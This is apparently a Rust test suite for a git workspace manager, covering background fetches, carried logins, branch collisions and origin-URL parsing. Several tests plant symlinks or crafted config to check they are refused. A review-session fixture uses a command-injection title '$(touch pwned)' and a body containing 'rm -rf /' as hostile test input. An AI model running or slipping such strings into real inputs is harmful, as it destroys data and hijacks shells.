    async fn kept_objects_that_are_a_link_or_hold_one_are_dropped_before_the_token_fetch() {
        let t = Ahead::with(Some(secrets_with_token()));
        t.setup.factory_on(t.remote.project, "rawphp");
        t.setup.create(&t.remote, "main", "first").await;
        let clone = t.setup.clone_of(t.remote.project);
        let kept = t
            .setup
            .data
            .path()
            .join("fetches")
            .join(format!("{}-ahead.objects", t.remote.project));
        let is_link = |path: &Path| {
            std::fs::symlink_metadata(path)
                .map(|meta| meta.file_type().is_symlink())
                .unwrap_or(false)
        };
        t.clock.advance(LONG_AGO);
        t.round().await;
        std::fs::remove_dir_all(&kept).unwrap();
        std::os::unix::fs::symlink(clone.join("objects"), &kept).unwrap();
        t.remote.push("main", &[("A.md", "a\n")]);
        t.clock.advance(LONG_AGO);

        t.round().await;

        assert!(!is_link(&kept));
        assert!(clone.join("objects/info").is_dir());
        assert_eq!(t.origin("main"), t.setup.remote_at(&t.remote, "main"));
        let planted = kept.join("pack/planted.pack");
        std::os::unix::fs::symlink(clone.join("HEAD"), &planted).unwrap();
        t.remote.push("main", &[("B.md", "b\n")]);
        t.clock.advance(LONG_AGO);

        t.round().await;

        assert!(!is_link(&planted));
        assert_eq!(t.origin("main"), t.setup.remote_at(&t.remote, "main"));
    }

    #[tokio::test]
    async fn a_ref_the_clone_fetched_while_the_background_fetch_downloaded_is_not_moved_back() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.remote.push("main", &[("A.md", "a\n")]);
        t.clock.advance(LONG_AGO);
        let (blocked, release) = t.pause_after_download();
        let tasks = t.setup.workspaces.inner.fetch_ahead_round().await;
        t.until_exists(&blocked).await;
        t.remote.push("main", &[("B.md", "b\n")]);
        let latest = t.setup.remote_at(&t.remote, "main");
        git(
            &t.setup.clone_of(t.remote.project),
            &["fetch", "-q", "origin"],
        );

        std::fs::write(&release, "").unwrap();
        for task in tasks {
            task.await.unwrap();
        }

        assert_eq!(t.origin("main"), latest);
    }

    #[tokio::test]
    async fn a_create_that_fetched_while_the_background_fetch_downloaded_keeps_its_refs() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.remote.push("main", &[("A.md", "a\n")]);
        t.clock.advance(LONG_AGO);
        let (blocked, release) = t.pause_after_download();
        let tasks = t.setup.workspaces.inner.fetch_ahead_round().await;
        t.until_exists(&blocked).await;
        t.remote.push("main", &[("B.md", "b\n")]);
        let latest = t.setup.remote_at(&t.remote, "main");
        let id = t.setup.create(&t.remote, "main", "second").await;
        assert_eq!(t.head(id).await, latest);

        std::fs::write(&release, "").unwrap();
        for task in tasks {
            task.await.unwrap();
        }

        assert_eq!(t.origin("main"), latest);
    }

    #[tokio::test]
    async fn a_background_fetch_a_create_overtook_does_not_age_the_creates_fetch() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        let (blocked, release) = t.pause_after_download();
        let tasks = t.setup.workspaces.inner.fetch_ahead_round().await;
        t.until_exists(&blocked).await;
        t.clock.advance(Duration::from_secs(60));
        t.setup.create(&t.remote, "main", "second").await;
        std::fs::write(&release, "").unwrap();
        for task in tasks {
            task.await.unwrap();
        }
        t.clock.advance(Duration::from_secs(70));

        let mark = t.mark();
        t.setup.create(&t.remote, "main", "third").await;

        assert_eq!(t.calls_since(mark, "fetch"), Vec::new());
    }

    #[tokio::test]
    async fn a_create_that_fetches_keeps_the_default_branch_the_background_fetch_read() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        default_trunk(&t.remote);
        t.clock.advance(LONG_AGO);
        t.round().await;
        t.remote.push("feature", &[("F.md", "f\n")]);
        t.clock.advance(Duration::from_secs(10));
        let mark = t.mark();
        t.setup.create(&t.remote, "feature", "fetches").await;
        assert!(!t.calls_since(mark, "fetch").is_empty());
        t.clock.advance(Duration::from_secs(10));

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "", "empty").await;

        assert_eq!(t.calls_since(mark, "ls-remote"), Vec::new());
        assert_eq!(t.setup.body(id).base, "trunk");
    }

    #[tokio::test]
    async fn a_background_fetch_of_a_repo_moved_while_it_downloaded_lands_nothing() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.remote.push("feature", &[("F.md", "f\n")]);
        t.clock.advance(LONG_AGO);
        let (blocked, release) = t.pause_after_download();
        let tasks = t.setup.workspaces.inner.fetch_ahead_round().await;
        t.until_exists(&blocked).await;
        let gone = t.setup.remotes.path().join("gone.git");
        move_repo(&t.setup, t.remote.project, &gone.to_string_lossy());
        let moved = t
            .setup
            .workspaces
            .create(t.remote.project, "main", "after-move")
            .await;
        assert!(moved.is_err());

        std::fs::write(&release, "").unwrap();
        for task in tasks {
            task.await.unwrap();
        }

        let clone = t.setup.clone_of(t.remote.project);
        assert_eq!(
            git(
                &clone,
                &[
                    "for-each-ref",
                    "--format=%(refname)",
                    "refs/remotes/origin/"
                ]
            ),
            ""
        );
    }

    #[tokio::test]
    async fn a_background_fetch_counts_from_when_it_started() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        let (blocked, release) = t.pause_after_download();
        let tasks = t.setup.workspaces.inner.fetch_ahead_round().await;
        t.until_exists(&blocked).await;
        t.clock.advance(Duration::from_secs(100));
        std::fs::write(&release, "").unwrap();
        for task in tasks {
            task.await.unwrap();
        }
        t.remote.push("main", &[("A.md", "a\n")]);
        let latest = t.setup.remote_at(&t.remote, "main");
        t.clock.advance(Duration::from_secs(30));

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "main", "second").await;

        assert!(!t.calls_since(mark, "fetch").is_empty());
        assert_eq!(t.head(id).await, latest);
    }

    #[tokio::test]
    async fn the_background_loop_fetches_without_being_asked() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.remote.push("main", &[("A.md", "a\n")]);
        let latest = t.setup.remote_at(&t.remote, "main");

        let fetched = async {
            while t.origin("main") != latest {
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
        };
        tokio::select! {
            () = t.setup.workspaces.fetch_ahead() => unreachable!("the loop ended"),
            done = tokio::time::timeout(WAIT, fetched) => done.expect("no background fetch ran"),
        }
    }

    #[tokio::test]
    async fn a_default_branch_read_more_than_two_minutes_ago_is_asked_again_after_a_later_fetch() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        t.clock.advance(LONG_AGO);
        t.round().await;
        default_trunk(&t.remote);
        t.clock.advance(Duration::from_secs(100));
        t.remote.push("late", &[("LATE.md", "late\n")]);
        t.setup.create(&t.remote, "late", "on-late").await;
        t.clock.advance(Duration::from_secs(50));

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "", "empty").await;

        assert!(!t.calls_since(mark, "ls-remote").is_empty());
        assert_eq!(t.calls_since(mark, "fetch"), Vec::new());
        assert_eq!(t.setup.body(id).base, "trunk");
    }

    #[tokio::test]
    async fn the_default_branch_a_create_asked_for_is_used_for_two_minutes() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        default_trunk(&t.remote);
        t.clock.advance(LONG_AGO);
        t.setup.create(&t.remote, "", "asks").await;
        t.clock.advance(FRESH);

        let mark = t.mark();
        let id = t.setup.create(&t.remote, "", "remembers").await;

        assert_eq!(t.calls_since(mark, "ls-remote"), Vec::new());
        assert_eq!(t.calls_since(mark, "fetch"), Vec::new());
        assert_eq!(t.setup.body(id).base, "trunk");
    }

    #[tokio::test]
    async fn a_moved_repo_leaves_no_default_branch_of_the_old_one_in_the_clone() {
        let t = Ahead::new();
        t.setup.create(&t.remote, "main", "first").await;
        default_trunk(&t.remote);
        t.round().await;
        let moved = t.setup.project(&[("MOVED.md", "moved\n")]);
        move_repo(&t.setup, t.remote.project, &moved.bare.to_string_lossy());

        t.setup.create(&t.remote, "main", "after-move").await;

        let clone = t.setup.clone_of(t.remote.project);
        let succeeds = |args: &[&str]| {
            Command::new("git")
                .args(args)
                .current_dir(&clone)
                .output()
                .unwrap()
                .status
                .success()
        };
        let symbolic = succeeds(&["symbolic-ref", "-q", "refs/remotes/origin/HEAD"]);
        let resolves = succeeds(&["rev-parse", "--verify", "-q", "refs/remotes/origin/HEAD"]);
        assert!(
            !symbolic || resolves,
            "refs/remotes/origin/HEAD names a branch that is gone"
        );
    }
}

mod placement_login {
    use super::*;
    use foundry_proto::factory::{HostOptions, ProjectHost, VimsOptions};

    fn host_on(setup: &Setup, project: ProjectId, login: &str) {
        let mut store = setup.store.lock().unwrap();
        let mut settings = store.settings().unwrap();
        settings.seq += 1;
        settings.project_host.insert(
            project,
            ProjectHost {
                on: true,
                paused: false,
                login: login.into(),
                options: HostOptions::Vims(VimsOptions::default()),
            },
        );
        assert!(store.apply_settings(settings).unwrap());
    }

    #[tokio::test]
    async fn a_create_that_carries_a_login_fetches_with_its_token_while_the_factory_is_off() {
        let setup = Setup::with_git_log(Some(secrets_with_token()));
        let remote = setup.project(&[("README.md", "hello\n")]);
        host_on(&setup, remote.project, "rawphp");
        setup
            .workspaces
            .create_as(
                remote.project,
                "gate",
                new_branch("main", "fac/3-1"),
                Provision::None,
                tag(remote.project, "run"),
                Some("rawphp".into()),
            )
            .await
            .unwrap();
        let calls = setup.git_calls();
        assert_eq!(
            calls.iter().filter(|(token, ..)| *token).count(),
            1,
            "{calls:#?}"
        );
    }

    #[tokio::test]
    async fn a_carried_login_is_used_in_place_of_the_projects_logins() {
        let setup = Setup::with_secrets(Arc::new(MemorySecrets::default()));
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.factory_on_logins(remote.project, &["nobody", "placed"]);
        let err = setup
            .workspaces
            .create_as(
                remote.project,
                "gate",
                new_branch("main", "fac/3-1"),
                Provision::None,
                tag(remote.project, "run"),
                Some("placed".into()),
            )
            .await
            .unwrap_err();
        assert!(matches!(err, WorkspaceError::NoToken(_)), "{err:?}");
        assert!(err.to_string().contains("placed"), "{err}");
        assert!(!err.to_string().contains("nobody"), "{err}");
        assert!(setup.workspace_records().is_empty());
    }

    #[tokio::test]
    async fn a_carried_login_that_is_none_of_the_projects_logins_is_refused_and_no_token_is_read() {
        let setup = Setup::with_git_log(Some(secrets_with_token()));
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.factory_on(remote.project, "nobody");
        host_on(&setup, remote.project, "hosted");
        let err = setup
            .workspaces
            .create_as(
                remote.project,
                "gate",
                new_branch("main", "fac/3-1"),
                Provision::None,
                tag(remote.project, "run"),
                Some("rawphp".into()),
            )
            .await
            .unwrap_err();
        assert!(matches!(err, WorkspaceError::LoginRefused(_)), "{err:?}");
        let calls = setup.git_calls();
        assert!(!calls.iter().any(|(token, ..)| *token), "{calls:#?}");
        assert!(setup.workspace_records().is_empty());
    }

    #[tokio::test]
    async fn a_carried_login_of_a_factory_or_host_that_is_off_is_refused_and_no_token_is_read() {
        let setup = Setup::with_git_log(Some(secrets_with_token()));
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.factory_on_logins(remote.project, &["placed"]);
        host_on(&setup, remote.project, "hosted");
        {
            let mut store = setup.store.lock().unwrap();
            let mut settings = store.settings().unwrap();
            settings.seq += 1;
            settings
                .project_factory
                .get_mut(&remote.project)
                .unwrap()
                .on = false;
            settings.project_host.get_mut(&remote.project).unwrap().on = false;
            assert!(store.apply_settings(settings).unwrap());
        }
        for login in ["placed", "hosted"] {
            let err = setup
                .workspaces
                .create_as(
                    remote.project,
                    "gate",
                    new_branch("main", "fac/3-1"),
                    Provision::None,
                    tag(remote.project, "run"),
                    Some(login.into()),
                )
                .await
                .unwrap_err();
            assert!(
                matches!(err, WorkspaceError::LoginRefused(_)),
                "{login}: {err:?}"
            );
        }
        let calls = setup.git_calls();
        assert!(!calls.iter().any(|(token, ..)| *token), "{calls:#?}");
        assert!(setup.workspace_records().is_empty());
    }

    #[tokio::test]
    async fn a_create_with_no_login_carried_fetches_as_it_did() {
        let setup = Setup::with_git_log(Some(secrets_with_token()));
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup
            .workspaces
            .create_as(
                remote.project,
                "gate",
                new_branch("main", "fac/3-1"),
                Provision::None,
                tag(remote.project, "run"),
                None,
            )
            .await
            .unwrap();
        let calls = setup.git_calls();
        assert!(!calls.iter().any(|(token, ..)| *token), "{calls:#?}");
    }
}

mod perf_workspace_create {
    use super::*;

    #[tokio::test]
    async fn an_authenticated_create_skips_the_fetch_while_no_remote_ref_moved() {
        let setup = Setup::with_git_log(Some(secrets_with_token()));
        let remote = setup.project(&[("FILE.txt", "v1\n")]);
        setup.factory_on(remote.project, "rawphp");

        let tag1 = FactoryTag {
            project: remote.project,
            run: "acme/repo__1__1".into(),
        };
        let w1 = setup
            .workspaces
            .create_with(
                remote.project,
                "run-1",
                Checkout::NewBranch {
                    base: "main".into(),
                    branch: None,
                },
                crate::workspaces::Setup::None,
                Some(tag1),
            )
            .await
            .unwrap();

        let before_same_calls = setup.git_calls().len();
        let tag_same = FactoryTag {
            project: remote.project,
            run: "acme/repo__1b__1".into(),
        };
        let w_same = setup
            .workspaces
            .create_with(
                remote.project,
                "run-1b",
                Checkout::NewBranch {
                    base: "main".into(),
                    branch: None,
                },
                crate::workspaces::Setup::None,
                Some(tag_same),
            )
            .await
            .unwrap();
        let same_calls = &setup.git_calls()[before_same_calls..];
        assert!(
            same_calls
                .iter()
                .any(|(token, _, args, _, _)| *token && args.contains(" ls-remote ")),
            "unchanged remote should verify refs with token ls-remote: {same_calls:?}"
        );
        assert!(
            !same_calls
                .iter()
                .any(|(_, _, args, _, _)| args.split_whitespace().any(|a| a == "fetch")),
            "unchanged remote should skip git fetch: {same_calls:?}"
        );

        let before_calls = setup.git_calls().len();
        remote.push("main", &[("FILE.txt", "v2\n")]);
        let tag2 = FactoryTag {
            project: remote.project,
            run: "acme/repo__2__1".into(),
        };
        let w2 = setup
            .workspaces
            .create_with(
                remote.project,
                "run-2",
                Checkout::NewBranch {
                    base: "main".into(),
                    branch: None,
                },
                crate::workspaces::Setup::None,
                Some(tag2),
            )
            .await
            .unwrap();

        let wt2 = setup.workspaces.worktree(w2).await.unwrap();
        assert_eq!(
            std::fs::read_to_string(wt2.join("FILE.txt")).unwrap(),
            "v2\n"
        );

        let new_calls = &setup.git_calls()[before_calls..];
        assert!(
            new_calls
                .iter()
                .any(|(_, _, args, _, _)| args.split_whitespace().any(|a| a == "fetch")),
            "a moved remote ref should be fetched: {new_calls:?}"
        );
        assert!(
            !new_calls
                .iter()
                .any(|(_, _, args, _, _)| args.starts_with("symbolic-ref HEAD")),
            "should read worktree HEAD directly without git symbolic-ref: {new_calls:?}"
        );

        let _ = setup.workspaces.archive(w1, true).await;
        let _ = setup.workspaces.archive(w_same, true).await;
        let _ = setup.workspaces.archive(w2, true).await;
    }

    fn scripted_git(dir: &Path, on: &str, then: &str) -> PathBuf {
        use std::os::unix::fs::PermissionsExt as _;
        let real = Command::new("sh")
            .args(["-c", "command -v git"])
            .output()
            .unwrap();
        let real = String::from_utf8(real.stdout).unwrap();
        let script = dir.join("scripted-git.sh");
        std::fs::write(
            &script,
            format!(
                "#!/bin/sh\nREAL='{real}'\ncase \"$*\" in *\"{on}\"*)\n{then}\n;;\nesac\n\
                 exec \"$REAL\" \"$@\"\n",
                real = real.trim(),
            ),
        )
        .unwrap();
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
        script
    }

    fn worktree_add_breaking_git(dir: &Path, before: &str, after: &str) -> PathBuf {
        scripted_git(
            dir,
            "worktree add",
            &format!(
                "next=; for a in \"$@\"; do if [ -n \"$next\" ]; then folder=\"$a\"; break; fi; \
                 [ \"$a\" = -- ] && next=1; done\n{before}\n\"$REAL\" \"$@\" || exit $?\n{after}"
            ),
        )
    }

    async fn create_with_breaking_git(
        setup: &Setup,
        remote: &Remote,
        before: &str,
        after: &str,
    ) -> WorkspaceError {
        let git_script = worktree_add_breaking_git(setup.remotes.path(), before, after);
        setup
            .workspaces_as(setup.me, setup.store.clone())
            .with_git(&git_script)
            .create(remote.project, "main", "broken")
            .await
            .unwrap_err()
    }

    fn assert_nothing_left(setup: &Setup, remote: &Remote) {
        let clone = setup.clone_of(remote.project);
        let branches = git(
            &clone,
            &["for-each-ref", "--format=%(refname)", "refs/heads/"],
        );
        assert!(
            !branches.lines().any(|b| b == "refs/heads/broken"),
            "{branches}"
        );
        let listed = git(&clone, &["worktree", "list", "--porcelain"]);
        assert!(!listed.contains("broken"), "{listed}");
        let records = setup.store.lock().unwrap().since(setup.me, 0).unwrap();
        assert!(
            !records
                .iter()
                .any(|r| matches!(r, AnyRecord::Workspace(w) if w.body.name == "broken")),
            "{records:?}"
        );
    }

    #[tokio::test]
    async fn a_worktree_add_that_fails_after_making_its_branch_removes_the_branch() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.create(&remote, "main", "warm").await;

        let err = create_with_breaking_git(
            &setup,
            &remote,
            "",
            "echo 'error: checkout broke' >&2; exit 1",
        )
        .await;

        assert!(
            matches!(&err, WorkspaceError::Git { command: "worktree", stderr } if stderr.contains("checkout broke")),
            "{err}"
        );
        assert_nothing_left(&setup, &remote);
        setup.create(&remote, "main", "broken").await;
    }

    #[tokio::test]
    async fn a_branch_packed_by_another_worktree_after_the_plan_is_refused_and_kept() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.create(&remote, "main", "warm").await;
        let racing = scripted_git(
            setup.remotes.path(),
            "branch --quiet --no-track -- broken",
            "\"$REAL\" branch --no-track broken origin/main && \"$REAL\" pack-refs --all",
        );

        let err = setup
            .workspaces_as(setup.me, setup.store.clone())
            .with_git(&racing)
            .create(remote.project, "main", "broken")
            .await
            .unwrap_err();

        assert!(
            matches!(&err, WorkspaceError::BranchExists(b) if b == "broken"),
            "{err}"
        );
        let clone = setup.clone_of(remote.project);
        assert!(
            !clone.join("refs/heads/broken").exists(),
            "the branch should be packed"
        );
        assert_eq!(
            git(&clone, &["rev-parse", "--verify", "refs/heads/broken"]).trim(),
            setup.remote_at(&remote, "refs/heads/main")
        );
    }

    #[tokio::test]
    async fn a_worktree_add_refused_for_its_folder_is_not_read_as_a_taken_branch() {
        let setup = Setup::new();
        let remote = setup.project(&[("README.md", "hello\n")]);
        setup.create(&remote, "main", "warm").await;

        let err = create_with_breaking_git(
            &setup,
            &remote,
            "mkdir -p \"$folder\"; echo left > \"$folder/left\"",
            "",
        )
        .await;

        assert!(
            matches!(&err, WorkspaceError::Git { command: "worktree", stderr } if stderr.contains("already exists")),
            "{err}"
        );
        assert_nothing_left(&setup, &remote);
    }

    async fn factory_create(
        workspaces: &Workspaces,
        project: ProjectId,
        run: &str,
    ) -> Result<WorkspaceId, WorkspaceError> {
        workspaces
            .create_with(
                project,
                run,
                Checkout::NewBranch {
                    base: "main".into(),
                    branch: None,
                },
                crate::workspaces::Setup::None,
                Some(FactoryTag {
                    project,
                    run: format!("acme/repo__{run}__1"),
                }),
            )
            .await
    }

    #[tokio::test]
    async fn a_token_ref_check_that_fails_fails_the_create_as_its_fetch() {
        let setup = Setup::with_secrets(secrets_with_token());
        let remote = setup.project(&[("FILE.txt", "v1\n")]);
        setup.factory_on(remote.project, "rawphp");
        factory_create(&setup.workspaces, remote.project, "run-1")
            .await
            .unwrap();
        let refusing = scripted_git(
            setup.remotes.path(),
            "ls-remote",
            "echo 'fatal: token refused' >&2; exit 128",
        );
        let workspaces = setup
            .workspaces_as(setup.me, setup.store.clone())
            .with_secrets(secrets_with_token())
            .with_git(&refusing);

        let err = factory_create(&workspaces, remote.project, "run-2")
            .await
            .unwrap_err();

        assert!(
            matches!(&err, WorkspaceError::Git { command: "fetch", stderr } if stderr.contains("token refused")),
            "{err}"
        );
        let clone = setup.clone_of(remote.project);
        let branches = git(
            &clone,
            &["for-each-ref", "--format=%(refname)", "refs/heads/"],
        );
        assert!(!branches.contains("run-2"), "{branches}");
        let records = setup.store.lock().unwrap().since(setup.me, 0).unwrap();
        assert!(
            !records
                .iter()
                .any(|r| matches!(r, AnyRecord::Workspace(w) if w.body.name == "run-2")),
            "{records:?}"
        );
    }

    #[tokio::test]
    async fn a_clone_ref_planted_while_the_remote_stayed_still_makes_the_token_create_fetch() {
        let setup = Setup::with_git_log(Some(secrets_with_token()));
        let remote = setup.project(&[("FILE.txt", "v1\n")]);
        setup.factory_on(remote.project, "rawphp");
        factory_create(&setup.workspaces, remote.project, "run-1")
            .await
            .unwrap();
        let main = setup.remote_at(&remote, "refs/heads/main");
        let clone = setup.clone_of(remote.project);
        let planted = git(
            &clone,
            &[
                "-c",
                "user.name=Foundry Test",
                "-c",
                "user.email=test@foundry.invalid",
                "-c",
                "commit.gpgsign=false",
                "commit-tree",
                &format!("{main}^{{tree}}"),
                "-p",
                &main,
                "-m",
                "planted",
            ],
        );
        git(
            &clone,
            &["update-ref", "refs/remotes/origin/main", planted.trim()],
        );
        let mark = setup.git_calls().len();

        let id = factory_create(&setup.workspaces, remote.project, "run-2")
            .await
            .unwrap();

        let calls = &setup.git_calls()[mark..];
        assert!(
            calls
                .iter()
                .any(|(_, _, args, _, _)| args.split_whitespace().any(|a| a == "fetch")),
            "{calls:?}"
        );
        let worktree = setup.workspaces.worktree(id).await.unwrap();
        assert_eq!(git(&worktree, &["rev-parse", "HEAD"]).trim(), main);
        assert_eq!(
            git(&clone, &["rev-parse", "refs/remotes/origin/main"]).trim(),
            main
        );
    }

    #[tokio::test]
    async fn a_remote_where_only_a_tag_moved_lands_the_tag_on_the_next_create() {
        let setup = Setup::with_secrets(secrets_with_token());
        let remote = setup.project(&[("FILE.txt", "v1\n")]);
        setup.factory_on(remote.project, "rawphp");
        factory_create(&setup.workspaces, remote.project, "run-1")
            .await
            .unwrap();
        git(&remote.src(), &["tag", "v1"]);
        git(&remote.src(), &["push", "-q", "origin", "v1"]);

        factory_create(&setup.workspaces, remote.project, "run-2")
            .await
            .unwrap();

        let clone = setup.clone_of(remote.project);
        assert_eq!(
            git(&clone, &["rev-parse", "--verify", "refs/tags/v1"]).trim(),
            setup.remote_at(&remote, "refs/tags/v1")
        );
    }

    #[tokio::test]
    async fn a_packed_branch_without_a_loose_file_refuses_a_case_only_collision_natively() {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("FILE.txt", "v1\n")]);
        let seed = setup.create(&remote, "main", "seed").await;
        setup.workspaces.archive(seed, false).await.unwrap();
        let clone = setup.clone_of(remote.project);
        let main = setup.remote_at(&remote, "refs/heads/main");
        git(&clone, &["branch", "fix-login", &main]);
        git(&clone, &["pack-refs", "--all"]);
        assert!(!clone.join("refs/heads/fix-login").exists());
        let packed = std::fs::read_to_string(clone.join("packed-refs")).unwrap();
        assert!(packed.contains("refs/heads/fix-login"), "{packed}");
        let mark = setup.git_calls().len();

        let err = setup
            .workspaces
            .create(remote.project, "main", "Fix Login")
            .await
            .unwrap_err();

        assert!(
            matches!(&err, WorkspaceError::BranchExists(b) if b == "Fix-Login"),
            "{err}"
        );
        let calls = &setup.git_calls()[mark..];
        assert!(
            !calls.iter().any(|(_, _, args, _, _)| {
                args.contains("for-each-ref") && args.contains("refs/heads/")
            }),
            "{calls:?}"
        );
    }

    #[tokio::test]
    async fn a_symbolic_ref_under_refs_heads_falls_back_to_for_each_ref_and_refuses_a_taken_branch()
    {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("FILE.txt", "v1\n")]);
        let seed = setup.create(&remote, "main", "seed").await;
        setup.workspaces.archive(seed, false).await.unwrap();
        let clone = setup.clone_of(remote.project);
        let main = setup.remote_at(&remote, "refs/heads/main");
        git(&clone, &["branch", "fix-login", &main]);
        git(
            &clone,
            &["symbolic-ref", "refs/heads/alias", "refs/heads/fix-login"],
        );
        let mark = setup.git_calls().len();

        let err = setup
            .workspaces
            .create(remote.project, "main", "Alias")
            .await
            .unwrap_err();

        assert!(
            matches!(&err, WorkspaceError::BranchExists(b) if b == "Alias"),
            "{err}"
        );
        let calls = &setup.git_calls()[mark..];
        assert!(
            calls.iter().any(|(_, _, args, _, _)| {
                args.contains("for-each-ref") && args.contains("refs/heads/")
            }),
            "{calls:?}"
        );
    }

    async fn a_moved_main_over_a_packed_line_starts_the_next_workspace(token: bool) {
        let setup = if token {
            Setup::with_secrets(secrets_with_token())
        } else {
            Setup::new()
        };
        let remote = setup.project(&[("FILE.txt", "v1\n")]);
        let create = async |run: &str| {
            if token {
                factory_create(&setup.workspaces, remote.project, run)
                    .await
                    .unwrap()
            } else {
                setup.create(&remote, "main", run).await
            }
        };
        if token {
            setup.factory_on(remote.project, "rawphp");
        }
        create("warm").await;
        let clone = setup.clone_of(remote.project);
        let old = setup.remote_at(&remote, "refs/heads/main");
        git(&clone, &["pack-refs", "--all"]);
        remote.push("main", &[("FILE.txt", "v2\n")]);
        let new = setup.remote_at(&remote, "refs/heads/main");
        setup.past_the_last_fetch();

        let id = create("next").await;

        let worktree = setup.workspaces.worktree(id).await.unwrap();
        assert_eq!(git(&worktree, &["rev-parse", "HEAD"]).trim(), new);
        assert_eq!(
            git(&clone, &["rev-parse", "refs/remotes/origin/main"]).trim(),
            new
        );
        let packed = std::fs::read_to_string(clone.join("packed-refs")).unwrap();
        assert!(
            packed.contains(&format!("{old} refs/remotes/origin/main")),
            "{packed}"
        );
    }

    #[tokio::test]
    async fn a_loose_origin_ref_over_an_older_packed_line_is_where_a_create_starts() {
        a_moved_main_over_a_packed_line_starts_the_next_workspace(false).await;
    }

    #[tokio::test]
    async fn a_loose_origin_ref_over_an_older_packed_line_is_where_a_token_create_starts() {
        a_moved_main_over_a_packed_line_starts_the_next_workspace(true).await;
    }

    async fn asks_git_for_the_origin_url(planted: impl Fn(&str) -> String) {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("FILE.txt", "v1\n")]);
        let warm = setup.create(&remote, "main", "warm").await;
        setup.workspaces.archive(warm, false).await.unwrap();
        let clone = setup.clone_of(remote.project);
        let url = git(&clone, &["config", "--get", "remote.origin.url"]);
        let config = std::fs::read_to_string(clone.join("config")).unwrap();
        std::fs::write(
            clone.join("config"),
            format!("{config}{}", planted(url.trim())),
        )
        .unwrap();
        let mark = setup.git_calls().len();

        setup.create(&remote, "main", "next").await;

        let calls = &setup.git_calls()[mark..];
        assert!(
            calls
                .iter()
                .any(|(_, _, args, _, _)| args.contains("--get remote.origin.url")),
            "{calls:?}"
        );
    }

    #[tokio::test]
    async fn a_clone_config_with_an_include_reads_the_origin_url_from_git() {
        asks_git_for_the_origin_url(|_| "[include]\n\tpath = missing.inc\n".to_owned()).await;
    }

    #[tokio::test]
    async fn a_quoted_origin_url_is_read_from_git() {
        asks_git_for_the_origin_url(|url| format!("[remote \"origin\"]\n\turl = \"{url}\"\n"))
            .await;
    }

    #[tokio::test]
    async fn an_origin_section_in_the_dotted_form_is_read_from_git() {
        asks_git_for_the_origin_url(|url| format!("[remote.origin]\n\turl = {url}\n")).await;
    }

    #[tokio::test]
    async fn an_origin_section_in_another_case_is_read_from_git() {
        asks_git_for_the_origin_url(|url| format!("[Remote \"origin\"]\n\turl = {url}\n")).await;
    }

    #[tokio::test]
    async fn a_continued_line_in_the_origin_section_is_read_from_git() {
        asks_git_for_the_origin_url(|url| {
            format!("[remote \"origin\"]\n\tdummy = x\\\n\turl = {url}\n")
        })
        .await;
    }

    #[tokio::test]
    async fn slashed_refs_are_read_natively_for_the_branch_check_and_the_base() {
        let setup = Setup::with_git_log(None);
        let remote = setup.project(&[("FILE.txt", "v1\n")]);
        remote.push("release/1.0", &[("FILE.txt", "release\n")]);
        let seed = setup.create(&remote, "main", "seed").await;
        setup.workspaces.archive(seed, false).await.unwrap();
        let clone = setup.clone_of(remote.project);
        let main = setup.remote_at(&remote, "refs/heads/main");
        git(&clone, &["branch", "team/fix-login", &main]);
        assert!(clone.join("refs/heads/team/fix-login").is_file());
        assert!(clone.join("refs/remotes/origin/release/1.0").is_file());
        let mark = setup.git_calls().len();

        let err = setup
            .workspaces
            .create_with(
                remote.project,
                "taken",
                Checkout::NewBranch {
                    base: "main".into(),
                    branch: Some("Team/Fix-Login".into()),
                },
                crate::workspaces::Setup::None,
                None,
            )
            .await
            .unwrap_err();
        assert!(
            matches!(&err, WorkspaceError::BranchExists(b) if b == "Team/Fix-Login"),
            "{err}"
        );
        let taken_calls = setup.git_calls()[mark..].to_vec();
        let id = setup.create(&remote, "release/1.0", "rel").await;

        let worktree = setup.workspaces.worktree(id).await.unwrap();
        assert_eq!(
            git(&worktree, &["rev-parse", "HEAD"]).trim(),
            setup.remote_at(&remote, "refs/heads/release/1.0")
        );
        assert!(
            !taken_calls
                .iter()
                .any(|(_, _, args, _, _)| args.starts_with("branch ")),
            "{taken_calls:?}"
        );
        let calls = &setup.git_calls()[mark..];
        assert!(
            !calls.iter().any(|(_, _, args, _, _)| {
                args.contains("for-each-ref") || args.contains("origin/release/1.0^{commit}")
            }),
            "{calls:?}"
        );
    }
}

mod review_session_setup {
    use super::*;

    const POSTER: &str = "original-solutions-foundry[bot]";
    const REVIEW_TOKEN: &str = "ghs_reviewTokenValue0123456789abcdefXYZ";
    const GATEWAY_KEY: &str = "sk-gateway-key-0123456789abcdef";

    fn review_of(sha: &str) -> ReviewSetup {
        ReviewSetup {
            repo: "rawphp/softfac".into(),
            pr: 12,
            issue: 9,
            attempt: 1,
            k: 2,
            base: "main".into(),
            base_sha: String::new(),
            head: sha.into(),
            title: "$(touch pwned)".into(),
            body: "-rf the body\n\n## Issue #9\n\nDo it; rm -rf /".into(),
            poster: POSTER.into(),
            token: REVIEW_TOKEN.into(),
            settles: Vec::new(),
        }
    }

    fn with_checkout(setup: &mut Setup) -> PathBuf {
        let tools = setup.remotes.path().join("tools");
